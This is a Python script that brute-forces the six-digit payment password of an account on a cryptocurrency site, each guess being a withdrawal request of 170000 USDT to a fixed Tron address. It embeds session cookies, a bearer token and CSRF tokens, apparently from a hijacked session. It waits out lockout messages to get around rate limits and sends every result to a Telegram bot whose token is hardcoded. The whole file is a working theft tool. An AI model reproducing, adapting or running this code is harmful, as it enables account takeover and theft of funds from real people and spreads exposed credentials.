import requests
import random
import json
import time
import sys

filename = "checked_keys.txt"

def downloadKeysFile():
    try:
        with open(filename, 'r') as file:
            lines = file.read().split()
            return set(lines)
    except Exception as e:
        return None

def uploadFileKeys(keys: set):
    if keys is None: return
    with open(filename, 'w') as file:
        for key in keys: file.write(key + '\n')
    
def genKey():
    number = random.randint(100000, 999999)
    return str(number)

def getKeysFile(filename):
    try:
        with open(filename, 'r') as file:
            return file.read().split()
    except Exception as e:
        raise(e)

def checkTime(startTime, limit):
    nowTime = time.time()
    total = nowTime - startTime
    print("\r" + " " * 20, end='\r', flush=True)
    print(f"limit: {int(limit - total)} second", end='\r', flush=True)
    if total >= limit: return True
    return False


def telegram(result:str):
    TOKEN = "9132282870:AAFz--gpUm2xp3DadDq1Liw_nBHbh83TiE8"
    CHAT_ID = "7392182547"

    url = f"https://api.telegram.org/bot{TOKEN}/sendMessage"

    data = {
        "chat_id": CHAT_ID,
        "text": result
    }

    response = requests.post(url, data=data)

def withdrawal(passkey: str):
    url = "https://ethu.cc/api/v1/withdrawal/apply"

    payload = {
        "network": "tron",
        "to_address": "TQ4yq5QTnKQmzrNSnDpsk1HgfwLgqbYonQ",
        "amount_usdt": "170000",
        "payment_password": passkey
    }

    headers = {
        "Cookie": "XSRF-TOKEN=A5tIBRBXavgZdUk3umE7DULw8dRaWbQshBZ9buMC; laravel_session=eyJpdiI6IkZ3aEQ2a3lYRUNQS1pmOHhIV3lZRGc9PSIsInZhbHVlIjoibWZCdWl6T0hCZHRFelVaSzdhVzNpWHArcVY4SWxPRDFQSlAxWG01MUJWenlNbStLNStNTWUxTm1keWwvZ0t5V2ZLOEx5alR0QmRtcjFlYmtsZlQxaGY1a3VwY1VaUHYyR2N1WTRsblN5Z2k1ekxqdmYwZzQycU9BRHdwckEyTDYiLCJtYWMiOiJhMWQwZWU4MDUyYzYyNTc4OGNmZDU2MTBiYzU5MDFlMDZmNWE5MzlhM2JmMWI5M2FmYmJjMTc3MzcxZTQyYjQ0IiwidGFnIjoiIn0%3D; XSRF-TOKEN=A5tIBRBXavgZdUk3umE7DULw8dRaWbQshBZ9buMC; laravel_session=eyJpdiI6IlJIUXFpSExJWEQ2dEwzQTRjaHdPTVE9PSIsInZhbHVlIjoiRi9hck9SdHlNY0gwZHpJS1YzczFqUE55ZnROWW1VblIrS1ArZjJ2QU0yMytiQ0RCaXJGd2p0emN6cHBuUWlVK1RudXZYR3grdVN0STZSNjBxTlNsd295VmF0V3pRVVpkV1h3YW9oVXRITkFIV3pjZkNEMy9MNk9XMmgwMENtcjQiLCJtYWMiOiIzYmE2Y2RiOWZkZjM3MGRkZmVkODIzNjc3NDUzZTNhYTBkNWJiMTk3OWVhOWZjZmFmYmNjNTAyYWJiMzcxYzllIiwidGFnIjoiIn0%3D",
        "authorization": "Bearer 7810|7eous8Z76YD92cnPBohSU9U6jMIGZipold0gvFZR1e5f8578",
        "x-csrf-token": "A5tIBRBXavgZdUk3umE7DULw8dRaWbQshBZ9buMC",
        "x-device-fingerprint": "a529a6cda79bff82776b0ee4f434cffd",
        "x-xsrf-token": "A5tIBRBXavgZdUk3umE7DULw8dRaWbQshBZ9buMC",
        "Content-Type": "application/json",
        "referer": "https://ethu.cc/app/withdrawal",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36",
    }

    response = requests.post(
        url,
        json=payload,
        headers=headers
    )
    print(f"{response.text} {passkey}")
    return json.loads(response.text)["message"]

def isNotExistKey(key, keys: set):
    if keys is None or key not in keys: return True
    return False

def addKey(key, keys: set):

    if keys is None: keys = {key}
    else: keys.add(key)

def run(key, keys, req: list):
    if isNotExistKey(key, keys):
        msg = withdrawal(key)
        req[1] = time.time()
        err = ("auth.errors.paymentPasswordLocked", "Too Many Attempts.")
        if msg == err[0] or msg == err[1]: 
            req[0] = 5 * 60
            uploadFileKeys(keys)
            return True
        else:
            req[0] = 0
            addKey(key, keys)
            telegram(f"{msg} {key}")
            return False

keys = downloadKeysFile()
req = [0, time.time()] #[limit, startTime]
lock = False

if len(sys.argv) < 2:
    key = None
    while(True):
        if checkTime(req[1], req[0]):
            if key is None: key = genKey()
            elif not lock: key = genKey()
            lock = run(key, keys, req)

elif len(sys.argv) == 2:
    try:
        keysfile = getKeysFile(sys.argv[1])
        i = 0
        while(i < len(keysfile)):
            if checkTime(req[1], req[0]):
                if not lock: i += 1
                lock = run(keysfile[i], keys, req)
    except Exception as e:
        print(e)